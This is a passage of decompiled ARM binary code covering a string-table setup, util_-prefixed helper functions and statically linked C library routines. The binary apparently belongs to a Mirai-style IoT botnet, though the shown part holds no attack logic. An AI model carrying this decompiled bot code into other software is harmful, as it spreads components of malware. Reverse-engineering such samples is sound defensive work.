  *(void **)(iVar1 + 0x1b0) = pvVar3;
  pvVar3 = malloc(8);
  util_memcpy(pvVar3,DAT_00017828,8);
  *(undefined2 *)(iVar1 + 0x1bc) = 8;
  *(void **)(iVar1 + 0x1b8) = pvVar3;
  pvVar3 = malloc(0xb);
  util_memcpy(pvVar3,DAT_0001782c,0xb);
  *(undefined2 *)(iVar1 + 0x1c4) = 0xb;
  *(void **)(iVar1 + 0x1c0) = pvVar3;
  pvVar3 = malloc(0xc);
  util_memcpy(pvVar3,DAT_00017830,0xc);
  *(undefined2 *)(iVar1 + 0x1cc) = 0xc;
  *(void **)(iVar1 + 0x1c8) = pvVar3;
  pvVar3 = malloc(0x12);
  util_memcpy(pvVar3,DAT_00017834,0x12);
  *(undefined2 *)(iVar1 + 0x1d4) = 0x12;
  *(void **)(iVar1 + 0x1d0) = pvVar3;
  pvVar3 = malloc(0x19);
  util_memcpy(pvVar3,DAT_00017838,0x19);
  *(undefined2 *)(iVar1 + 0x1dc) = 0x19;
  *(void **)(iVar1 + 0x1d8) = pvVar3;
  pvVar3 = malloc(0x6f);
  util_memcpy(pvVar3,DAT_0001783c,0x6f);
  *(undefined2 *)(iVar1 + 0x1e4) = 0x6f;
  *(void **)(iVar1 + 0x1e0) = pvVar3;
  pvVar3 = malloc(0x6f);
  util_memcpy(pvVar3,DAT_00017840,0x6f);
  *(undefined2 *)(iVar1 + 0x1ec) = 0x6f;
  *(void **)(iVar1 + 0x1e8) = pvVar3;
  pvVar3 = malloc(0x6e);
  util_memcpy(pvVar3,DAT_00017844,0x6e);
  *(undefined2 *)(iVar1 + 500) = 0x6e;
  *(void **)(iVar1 + 0x1f0) = pvVar3;
  pvVar3 = malloc(0x6e);
  util_memcpy(pvVar3,DAT_00017848,0x6e);
  *(undefined2 *)(iVar1 + 0x1fc) = 0x6e;
  *(void **)(iVar1 + 0x1f8) = pvVar3;
  pvVar3 = malloc(0x75);
  util_memcpy(pvVar3,DAT_0001784c,0x75);
  *(undefined2 *)(iVar1 + 0x204) = 0x75;
  *(void **)(iVar1 + 0x200) = pvVar3;
  pvVar3 = malloc(0x40);
  util_memcpy(pvVar3,DAT_00017850,0x40);
  *(undefined2 *)(iVar1 + 0x20c) = 0x40;
  *(void **)(iVar1 + 0x208) = pvVar3;
  pvVar3 = malloc(0x7b);
  util_memcpy(pvVar3,DAT_00017854,0x7b);
  *(undefined2 *)(iVar1 + 0x214) = 0x7b;
  *(void **)(iVar1 + 0x210) = pvVar3;
  pvVar3 = malloc(0x67);
  util_memcpy(pvVar3,DAT_00017858,0x67);
  *(undefined2 *)(iVar1 + 0x21c) = 0x67;
  *(void **)(iVar1 + 0x218) = pvVar3;
  pvVar3 = malloc(0x7b);
  util_memcpy(pvVar3,DAT_0001785c,0x7b);
  *(undefined2 *)(iVar1 + 0x224) = 0x7b;
  *(void **)(iVar1 + 0x220) = pvVar3;
  pvVar3 = malloc(0x50);
  util_memcpy(pvVar3,DAT_00017860,0x50);
  *(undefined2 *)(iVar1 + 0x22c) = 0x50;
  *(void **)(iVar1 + 0x228) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_00017864,0x52);
  *(undefined2 *)(iVar1 + 0x234) = 0x52;
  *(void **)(iVar1 + 0x230) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_00017868,0x52);
  *(undefined2 *)(iVar1 + 0x23c) = 0x52;
  *(void **)(iVar1 + 0x238) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_0001786c,0x52);
  *(undefined2 *)(iVar1 + 0x244) = 0x52;
  *(void **)(iVar1 + 0x240) = pvVar3;
  pvVar3 = malloc(0x53);
  util_memcpy(pvVar3,DAT_00017870,0x53);
  *(undefined2 *)(iVar1 + 0x24c) = 0x53;
  *(void **)(iVar1 + 0x248) = pvVar3;
  pvVar3 = malloc(0x65);
  util_memcpy(pvVar3,DAT_00017874,0x65);
  *(void **)(iVar1 + 0x250) = pvVar3;
  *(undefined2 *)(iVar1 + 0x254) = 0x65;
  return;
}

// ---- util_strlen @ 00017878 ----

void util_strlen(char *param_1)

{
  int iVar1;
  
  if (*param_1 == '\0') {
    return;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
  } while (param_1[iVar1] != '\0');
  return;
}

// ---- util_strcpy @ 000178a0 ----

int util_strcpy(char *param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  int iVar3;
  
  cVar1 = *param_2;
  if (cVar1 == '\0') {
    iVar2 = 0;
    iVar3 = iVar2;
  }
  else {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      iVar3 = iVar2;
    } while (param_2[iVar2] != '\0');
  }
  while( true ) {
    iVar2 = iVar2 + -1;
    *param_1 = cVar1;
    if (iVar2 == -1) break;
    param_2 = param_2 + 1;
    cVar1 = *param_2;
    param_1 = param_1 + 1;
  }
  return iVar3;
}

// ---- util_memcpy @ 000178e8 ----

void util_memcpy(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  if (param_3 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = *(undefined1 *)(iVar1 + param_2);
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_3);
  return;
}

// ---- util_zero @ 0001790c ----

void util_zero(int param_1,int param_2)

{
  int iVar1;
  
  if (param_2 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = 0;
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_2);
  return;
}

// ---- util_memsearch @ 00017930 ----

int util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  int iVar2;
  
  if ((param_4 <= param_2) && (0 < param_2)) {
    iVar1 = 0;
    iVar2 = 0;
    do {
      if (*(char *)(iVar1 + param_1) == *(char *)(param_3 + iVar2)) {
        iVar2 = iVar2 + 1;
        if (iVar2 == param_4) {
          return iVar1 + 1;
        }
      }
      else {
        iVar2 = 0;
      }
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_2);
  }
  return -1;
}

// ---- util_atoi @ 0001799c ----

uint util_atoi(byte *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  int extraout_r1;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  undefined4 uVar10;
  int iVar11;
  
  do {
    do {
      pbVar8 = param_1;
      param_1 = pbVar8 + 1;
      uVar6 = (uint)*pbVar8;
    } while (uVar6 == 9 || uVar6 == 0x20);
  } while (uVar6 == 10);
  if (uVar6 == 0x2d) {
    pbVar9 = pbVar8 + 2;
    uVar6 = (uint)*param_1;
    uVar10 = 0x80000000;
    bVar1 = true;
  }
  else {
    pbVar9 = param_1;
    if (uVar6 == 0x2b) {
      pbVar9 = pbVar8 + 2;
      uVar6 = (uint)*param_1;
    }
    uVar10 = 0x7fffffff;
    bVar1 = false;
  }
  __aeabi_uidivmod(uVar10,param_2);
  uVar2 = __aeabi_uidiv(uVar10,param_2);
  uVar3 = 0;
  iVar11 = 0;
  do {
    uVar4 = uVar6 - 0x61;
    iVar5 = uVar6 - 0x30;
    uVar7 = uVar6 - 0x41;
    if (9 < uVar6 - 0x30) {
      if (0x19 >= uVar7) {
        uVar4 = uVar7;
      }
      if (0x19 < uVar4) {
LAB_00017a9c:
        if (iVar11 < 0) {
          if (bVar1) {
            uVar3 = 0x80000000;
          }
          else {
            uVar3 = 0x7fffffff;
          }
        }
        else if (bVar1) {
          uVar3 = -uVar3;
        }
        return uVar3;
      }
      if (0x19 < uVar7) {
        iVar5 = 0x57;
      }
      else {
        iVar5 = 0x37;
      }
      iVar5 = uVar6 - iVar5;
    }
    if (param_2 <= iVar5) goto LAB_00017a9c;
    if ((uVar2 < uVar3 || iVar11 < 0) || (iVar11 = 1, extraout_r1 < iVar5 && uVar3 == uVar2)) {
      uVar6 = (uint)*pbVar9;
      iVar11 = -1;
      pbVar9 = pbVar9 + 1;
    }
    else {
      uVar3 = param_2 * uVar3 + iVar5;
      uVar6 = (uint)*pbVar9;
      pbVar9 = pbVar9 + 1;
    }
  } while( true );
}

// ---- util_local_addr @ 00017ad8 ----

undefined4 util_local_addr(void)

{
  int *piVar1;
  int __fd;
  undefined4 uVar2;
  sockaddr local_24;
  socklen_t local_14;
  
  local_14 = 0x10;
  piVar1 = __GI___errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_24.sa_data[2] = '\0';
    local_24.sa_data[3] = '\0';
    local_24.sa_data[4] = '\0';
    local_24.sa_data[5] = '\0';
  }
  else {
    builtin_strncpy(local_24.sa_data + 2,"\b\b\b\b",4);
    local_24.sa_family = 2;
    local_24.sa_data[0] = '\0';
    local_24.sa_data[1] = '5';
    connect(__fd,&local_24,0x10);
    getsockname(__fd,&local_24,&local_14);
    close(__fd);
  }
  uVar2._0_1_ = local_24.sa_data[2];
  uVar2._1_1_ = local_24.sa_data[3];
  uVar2._2_1_ = local_24.sa_data[4];
  uVar2._3_1_ = local_24.sa_data[5];
  return uVar2;
}

// ---- util_stristr @ 00017b6c ----

int util_stristr(byte *param_1,int param_2,char *param_3)

{
  byte *pbVar1;
  byte *pbVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  
  if (*param_3 == '\0') {
    iVar5 = 0;
  }
  else {
    iVar5 = 0;
    do {
      iVar5 = iVar5 + 1;
    } while (param_3[iVar5] != '\0');
  }
  iVar3 = 0;
  pbVar1 = param_1;
  do {
    while( true ) {
      if (param_2 < 1) {
        return -1;
      }
      pbVar2 = pbVar1 + 1;
      uVar6 = (uint)*pbVar1;
      uVar4 = (uint)(byte)param_3[iVar3];
      if (uVar6 - 0x41 < 0x1a) {
        uVar6 = uVar6 | 0x60;
      }
      if (uVar4 - 0x41 < 0x1a) {
        uVar4 = uVar4 | 0x60;
      }
      pbVar1 = pbVar2;
      if (uVar6 == uVar4) break;
      iVar3 = 0;
      param_2 = param_2 + -1;
    }
    iVar3 = iVar3 + 1;
    param_2 = param_2 + -1;
  } while (iVar5 != iVar3);
  return (int)pbVar2 - (int)param_1;
}

// ---- util_strcmp @ 00017bfc ----

undefined4 util_strcmp(char *param_1,char *param_2)

{
  int iVar1;
  int iVar2;
  bool bVar3;
  
  if (*param_1 == '\0') {
    iVar2 = 0;
  }
  else {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
    } while (param_1[iVar2] != '\0');
  }
  if (*param_2 == '\0') {
    iVar1 = 0;
  }
  else {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
    } while (param_2[iVar1] != '\0');
  }
  if (iVar2 == iVar1) {
    while( true ) {
      bVar3 = iVar2 == 0;
      iVar2 = iVar2 + -1;
      if (bVar3) {
        return 1;
      }
      if (*param_1 != *param_2) break;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    }
  }
  return 0;
}

// ---- util_strncmp @ 00017c7c ----

undefined4 util_strncmp(char *param_1,char *param_2,int param_3)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  bool bVar5;
  
  if (*param_1 == '\0') {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    do {
      iVar4 = iVar4 + 1;
    } while (param_1[iVar4] != '\0');
  }
  if (*param_2 == '\0') {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    do {
      iVar3 = iVar3 + 1;
    } while (param_2[iVar3] != '\0');
  }
  iVar1 = iVar3 - param_3;
  if (param_3 <= iVar3) {
    iVar1 = iVar4 - param_3;
    iVar3 = iVar4;
  }
  if (iVar1 < 0 == SBORROW4(iVar3,param_3)) {
    while (bVar5 = param_3 != 0, param_3 = param_3 + -1, bVar5) {
      if (*param_1 != *param_2) goto LAB_00017cfc;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    }
    uVar2 = 1;
  }
  else {
LAB_00017cfc:
    uVar2 = 0;
  }
  return uVar2;
}

// ---- util_itoa @ 00017d10 ----

char * util_itoa(uint param_1,int param_2,char *param_3)

{
  char *pcVar1;
  int extraout_r1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  char cVar5;
  int iVar6;
  char acStack_43 [34];
  undefined1 local_21;
  
  if (param_3 != (char *)0x0) {
    if (param_1 == 0) {
      *param_3 = '0';
      param_3[1] = '\0';
    }
    else {
      uVar3 = param_1 >> 0x1f;
      if (param_2 != 10) {
        uVar3 = 0;
      }
      local_21 = 0;
      if (uVar3 != 0) {
        param_1 = -param_1;
      }
      iVar2 = 0x20;
      do {
        iVar6 = iVar2;
        __aeabi_uidivmod(param_1,param_2);
        cVar5 = (char)extraout_r1 + '0';
        if (9 < extraout_r1) {
          cVar5 = (char)extraout_r1 + '7';
        }
        acStack_43[iVar6 + 1] = cVar5;
        param_1 = __aeabi_uidiv(param_1,param_2);
        iVar2 = iVar6 + -1;
      } while (param_1 != 0);
      if (uVar3 != 0) {
        acStack_43[iVar6] = '-';
        iVar6 = iVar6 + -1;
      }
      pcVar4 = acStack_43 + iVar6 + 1;
      pcVar1 = param_3;
      if (acStack_43[iVar6 + 1] == '\0') {
        iVar2 = 0;
      }
      else {
        iVar2 = 0;
        do {
          iVar2 = iVar2 + 1;
        } while (pcVar4[iVar2] != '\0');
      }
      do {
        iVar2 = iVar2 + -1;
        *pcVar1 = *pcVar4;
        pcVar1 = pcVar1 + 1;
        pcVar4 = pcVar4 + 1;
      } while (iVar2 != -1);
    }
  }
  return param_3;
}

// ---- lstat @ 00018330 ----

int lstat(char *__file,stat *__buf)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  undefined1 auStack_70 [104];
  
  software_interrupt(0);
  if (__file < (char *)0xfffff001) {
    if (__file == (char *)0x0) {
      __xstat32_conv(auStack_70,__buf,0);
    }
  }
  else {
    iVar1 = __aeabi_read_tp();
    __file = (char *)0xffffffff;
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x18364)) = -extraout_r2;
  }
  return (int)__file;
}

// ---- prctl @ 00018394 ----

int prctl(int __option,...)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__option) {
    iVar1 = __aeabi_read_tp(__option,in_r1,__option,DAT_000183d4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x183c4)) = -extraout_r2;
    __option = -1;
  }
  return __option;
}

// ---- fd_to_DIR @ 000188c8 ----

undefined4 * fd_to_DIR(undefined4 param_1,uint param_2)

{
  undefined4 *__ptr;
  void *pvVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int iVar8;
  
  __ptr = (undefined4 *)malloc(0x30);
  iVar8 = DAT_00018990 + 0x188f0;
  if (__ptr != (undefined4 *)0x0) {
    uVar5 = 0;
    __ptr[1] = 0;
    __ptr[4] = 0;
    __ptr[2] = 0;
    if (param_2 < 0x200) {
      uVar5 = 0x200;
    }
    __ptr[5] = param_2;
    if (param_2 < 0x200) {
      __ptr[5] = uVar5;
    }
    *__ptr = param_1;
    pvVar1 = calloc(1,__ptr[5]);
    __ptr[3] = pvVar1;
    if (pvVar1 == (void *)0x0) {
      free(__ptr);
      __ptr = (undefined4 *)0x0;
    }
    else {
      puVar6 = (undefined4 *)(iVar8 + DAT_00018994);
      uVar2 = puVar6[1];
      uVar4 = puVar6[2];
      uVar7 = puVar6[3];
      uVar5 = puVar6[4];
      uVar3 = puVar6[5];
      __ptr[6] = *puVar6;
      __ptr[7] = uVar2;
      __ptr[8] = uVar4;
      __ptr[9] = uVar7;
      __ptr[10] = uVar5;
      __ptr[0xb] = uVar3;
    }
  }
  return __ptr;
}

// ---- fdopendir @ 00018a5c ----

DIR * fdopendir(int __fd)

{
  int iVar1;
  uint uVar2;
  DIR *pDVar3;
  int extraout_r2;
  int iVar4;
  int extraout_r2_00;
  int iVar5;
  int extraout_r3;
  stat sStack_68;
  
  iVar1 = fstat(__fd,&sStack_68);
  if (iVar1 == 0) {
    if ((sStack_68.st_mode & 0xf000) == 0x4000) {
      uVar2 = fcntl(__fd,3);
      if (uVar2 == 0xffffffff) {
        return (DIR *)0x0;
      }
      if ((uVar2 & 3) != 1) {
        pDVar3 = (DIR *)fd_to_DIR(__fd,sStack_68.st_blksize);
        return pDVar3;
      }
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2_00 + 0x18ad0);
      iVar5 = extraout_r3 + 0x15;
    }
    else {
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2 + 0x18a98);
      iVar5 = 0x14;
    }
    *(int *)(iVar1 + iVar4) = iVar5;
  }
  return (DIR *)0x0;
}

// ---- fgets @ 0001a808 ----

char * fgets(char *__s,int __n,FILE *__stream)

{
  int iVar1;
  char *pcVar2;
  undefined4 uVar3;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  int *piVar4;
  int *extraout_r2_01;
  int iVar5;
  uint uVar6;
  uint uVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  
  p_Var8 = __stream->_chain;
  if (p_Var8 == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (*(int *)(extraout_r2 + 0x40) != iVar1 + -0x490) {
      uVar3 = 1;
      piVar4 = (int *)(extraout_r2 + 0x38);
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_0001a86c;
        (*(code *)&SUB_ffff0fc0)(0,uVar3);
        uVar3 = extraout_r1;
        piVar4 = extraout_r2_00;
      } while (!bVar9);
      iVar5 = 0;
LAB_0001a86c:
      if (iVar5 != 0) {
        __lll_lock_wait_private((int *)(extraout_r2 + 0x38));
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar2 = fgets_unlocked(__s,__n,__stream);
  if ((p_Var8 == (_IO_FILE *)0x0) &&
     (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar3 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar9 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar3);
        uVar3 = extraout_r1_00;
        piVar4 = extraout_r2_01;
        uVar6 = uVar7;
      } while (!bVar9);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return pcVar2;
}

// ---- fflush_unlocked @ 0001abd4 ----

int fflush_unlocked(FILE *__stream)

{
  ushort uVar1;
  int iVar2;
  uint *puVar3;
  undefined4 uVar4;
  undefined4 extraout_r1;
  uint uVar5;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint extraout_r1_04;
  uint extraout_r1_05;
  int *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  uint *puVar7;
  uint *extraout_r2_02;
  ushort *puVar8;
  ushort *extraout_r2_03;
  uint *extraout_r2_04;
  int iVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  ushort *puVar14;
  int iVar15;
  int iVar16;
  bool bVar17;
  undefined8 uVar18;
  
  iVar15 = DAT_0001af68 + 0x1abe8;
  if (__stream == *(FILE **)(iVar15 + DAT_0001af6c)) {
    uVar1 = 0;
  }
  else {
    uVar1 = 0x100;
    if (__stream != (FILE *)0x0) {
      uVar1 = (ushort)__stream->_flags;
      if ((uVar1 & 0x40) == 0) {
        return uVar1 & 0x40;
      }
      iVar15 = __stdio_wcommit();
      if (iVar15 != 0) {
        return -1;
      }
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffbf;
      __stream->_IO_buf_base = __stream->_IO_read_end;
      return 0;
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_0001af70);
  iVar2 = __aeabi_read_tp();
  iVar2 = iVar2 + -0x490;
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_0001ac5c;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1;
      piVar6 = extraout_r2;
    } while (!bVar17);
    iVar9 = 0;
LAB_0001ac5c:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_0001af70);
  uVar5 = puVar3[1];
  **(int **)(iVar15 + DAT_0001af74) = **(int **)(iVar15 + DAT_0001af74) + 1;
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar5 = *puVar3;
      uVar4 = 0;
      puVar7 = puVar3;
      do {
        uVar10 = *puVar7;
        bVar17 = uVar5 <= uVar10;
        if (uVar10 != uVar5) break;
        (*(code *)&SUB_ffff0fc0)(uVar5,uVar4);
        uVar4 = extraout_r1_00;
        puVar7 = extraout_r2_00;
        uVar10 = uVar5;
      } while (!bVar17);
    } while (uVar10 != uVar5);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_0001af78);
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_0001ad38;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1_01;
      piVar6 = extraout_r2_01;
    } while (!bVar17);
    iVar9 = 0;
LAB_0001ad38:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_0001af78);
  uVar5 = puVar3[1];
  puVar14 = (ushort *)**(undefined4 **)(iVar15 + DAT_0001af6c);
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar10 = *puVar3;
      uVar5 = 0;
      puVar7 = puVar3;
      do {
        uVar11 = *puVar7;
        bVar17 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,uVar5);
        uVar5 = extraout_r1_02;
        puVar7 = extraout_r2_02;
        uVar11 = uVar10;
      } while (!bVar17);
    } while (uVar11 != uVar10);
    if (1 < (int)uVar11) {
      uVar5 = uVar5 + 0x81;
      software_interrupt(0);
    }
  }
  iVar9 = DAT_0001af7c;
  iVar16 = 0;
  do {
    if (puVar14 == (ushort *)0x0) {
      _stdio_openlist_dec_use();
      return iVar16;
    }
    if ((*puVar14 & 0x40) != 0) {
      if (**(int **)(iVar15 + iVar9) != 2) {
        if (*(int *)(puVar14 + 0x20) != iVar2) {
          uVar5 = 1;
          puVar8 = puVar14 + 0x1c;
          do {
            iVar12 = *(int *)puVar8;
            bVar17 = true;
            if (iVar12 != 0) goto LAB_0001ae34;
            (*(code *)&SUB_ffff0fc0)(0,uVar5);
            uVar5 = extraout_r1_03;
            puVar8 = extraout_r2_03;
          } while (!bVar17);
          iVar12 = 0;
LAB_0001ae34:
          if (iVar12 != 0) {
            __lll_lock_wait_private(puVar14 + 0x1c);
            uVar5 = extraout_r1_04;
          }
          *(int *)(puVar14 + 0x20) = iVar2;
        }
        *(int *)(puVar14 + 0x1e) = *(int *)(puVar14 + 0x1e) + 1;
      }
      if ((((uVar1 | *puVar14) ^ 0x140) & 0x340) == 0) {
        uVar18 = __stdio_wcommit(puVar14,uVar5);
        uVar5 = (uint)((ulonglong)uVar18 >> 0x20);
        if ((int)uVar18 == 0) {
          *(undefined4 *)(puVar14 + 0xe) = *(undefined4 *)(puVar14 + 4);
          *puVar14 = *puVar14 & 0xffbf;
        }
        else {
          iVar16 = -1;
        }
      }
      if ((**(int **)(iVar15 + iVar9) != 2) &&
         (iVar12 = *(int *)(puVar14 + 0x1e), *(int *)(puVar14 + 0x1e) = iVar12 + -1,
         iVar12 + -1 == 0)) {
        puVar14[0x20] = 0;
        puVar14[0x21] = 0;
        do {
          uVar10 = *(uint *)(puVar14 + 0x1c);
          uVar5 = 0;
          puVar3 = (uint *)(puVar14 + 0x1c);
          do {
            uVar11 = *puVar3;
            bVar17 = uVar10 <= uVar11;
            if (uVar11 != uVar10) break;
            (*(code *)&SUB_ffff0fc0)(uVar10);
            uVar5 = extraout_r1_05;
            puVar3 = extraout_r2_04;
            uVar11 = uVar10;
          } while (!bVar17);
        } while (uVar11 != uVar10);
        if (1 < (int)uVar11) {
          uVar5 = uVar5 + 0x81;
          software_interrupt(0);
        }
      }
    }
    puVar14 = *(ushort **)(puVar14 + 0x10);
  } while( true );
}

// ---- fgets_unlocked @ 0001af80 ----

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  uint uVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  
  pbVar4 = (byte *)__s;
  if (0 < __n) {
    do {
      __n = __n + -1;
      if (__n == 0) break;
      pbVar2 = (byte *)__stream->_IO_write_base;
      if (pbVar2 < __stream->_IO_write_end) {
        uVar3 = (uint)*pbVar2;
        *pbVar4 = *pbVar2;
        __stream->_IO_write_base = (char *)(pbVar2 + 1);
      }
      else {
        uVar1 = fgetc_unlocked(__stream);
        uVar3 = uVar1 & 0xff;
        if (uVar1 == 0xffffffff) {
          if ((__stream->_flags & 8) != 0) {
            return (char *)0x0;
          }
          break;
        }
        *pbVar4 = (byte)uVar1;
      }
      pbVar4 = pbVar4 + 1;
    } while (uVar3 != 10);
    if (__s < pbVar4) {
      *pbVar4 = 0;
      return __s;
    }
  }
  return (char *)0x0;
}

// ---- fputs_unlocked @ 0001b020 ----

int fputs_unlocked(char *__s,FILE *__stream)

{
  size_t __n;
  size_t sVar1;
  
  __n = strlen(__s);
  sVar1 = fwrite_unlocked(__s,1,__n,__stream);
  if (sVar1 != __n) {
    sVar1 = 0xffffffff;
  }
  return sVar1;
}

// ---- tcgetattr @ 0001b90c ----

int tcgetattr(int __fd,termios *__termios_p)

{
  int iVar1;
  void *__s;
  tcflag_t local_34;
  tcflag_t local_30;
  tcflag_t local_2c;
  tcflag_t local_28;
  cc_t local_24;
  undefined1 auStack_23 [19];
  
  iVar1 = ioctl(__fd,DAT_0001b984,&local_34);
  if (iVar1 == 0) {
    __termios_p->c_oflag = local_30;
    __termios_p->c_cflag = local_2c;
    __termios_p->c_lflag = local_28;
    __termios_p->c_iflag = local_34;
    __termios_p->c_line = local_24;
    __s = mempcpy(__termios_p->c_cc,auStack_23,0x13);
    memset(__s,0,0xd);
  }
  return iVar1;
}

// ---- initstate @ 0001d788 ----

char * initstate(uint __seed,char *__statebuf,size_t __statelen)

{
  int iVar1;
  int iVar2;
  int32_t *piVar3;
  undefined1 auStack_30 [20];
  
  iVar1 = DAT_0001d82c + 0x1d79c;
  iVar2 = iVar1 + DAT_0001d830;
  (**(code **)(iVar1 + DAT_0001d838))(auStack_30,*(undefined4 *)(iVar1 + DAT_0001d834),iVar2);
  (**(code **)(iVar1 + DAT_0001d83c))(iVar2);
  piVar3 = ((random_data *)(iVar1 + DAT_0001d840))->state;
  initstate_r(__seed,__statebuf,__statelen,(random_data *)(iVar1 + DAT_0001d840));
  (**(code **)(iVar1 + DAT_0001d844))(auStack_30,1);
  return (char *)(piVar3 + -1);
}

// ---- initstate_r @ 0001da54 ----

int initstate_r(uint __seed,char *__statebuf,size_t __statelen,random_data *__buf)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int extraout_r3;
  int extraout_r3_00;
  int iVar4;
  int32_t *piVar5;
  
  if (__statelen < 0x80) {
    if (__statelen < 0x20) {
      if (__statelen < 8) {
        iVar4 = __aeabi_read_tp();
        *(undefined4 *)(iVar4 + *(int *)(extraout_r3_00 + 0x1db1c)) = 0x16;
        *(undefined4 *)(iVar4 + *(int *)(DAT_0001db48 + 0x1db2c)) = 0x16;
        return -1;
      }
      iVar4 = 0;
    }
    else if (__statelen < 0x40) {
      iVar4 = 1;
    }
    else {
      iVar4 = 2;
    }
  }
  else if (__statelen < 0x100) {
    iVar4 = 3;
  }
  else {
    iVar4 = 4;
  }
  iVar3 = DAT_0001db3c + 0x1da68 + DAT_0001db40;
  iVar1 = *(int *)(iVar3 + iVar4 * 4 + 0x14);
  piVar5 = (int32_t *)(__statebuf + 4);
  uVar2 = *(undefined4 *)(iVar3 + iVar4 * 4);
  __buf->rand_deg = (int)(piVar5 + iVar1);
  *(char *)((int)&__buf->rand_type + 2) = (char)uVar2;
  *(char *)((int)&__buf->rand_type + 1) = (char)iVar1;
  *(char *)&__buf->rand_type = (char)iVar4;
  __buf->state = piVar5;
  srandom_r(__seed,__buf);
  iVar1 = extraout_r3;
  if (iVar4 != 0) {
    iVar1 = ((int)__buf->rptr - (int)piVar5 >> 2) * 5 + iVar4;
  }
  __statebuf[0] = '\0';
  __statebuf[1] = '\0';
  __statebuf[2] = '\0';
  __statebuf[3] = '\0';
  if (iVar4 != 0) {
    *(int *)__statebuf = iVar1;
  }
  return 0;
}

// ---- nprocessors_onln @ 0001e184 ----

int nprocessors_onln(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 *local_24 [2];
  
  iVar5 = DAT_0001e2ac + 0x1e198;
  iVar6 = 0;
  local_24[0] = (undefined4 *)0x0;
  iVar1 = __GI_config_open(iVar5 + DAT_0001e2b0);
  iVar3 = DAT_0001e2b8;
  if (iVar1 == 0) {
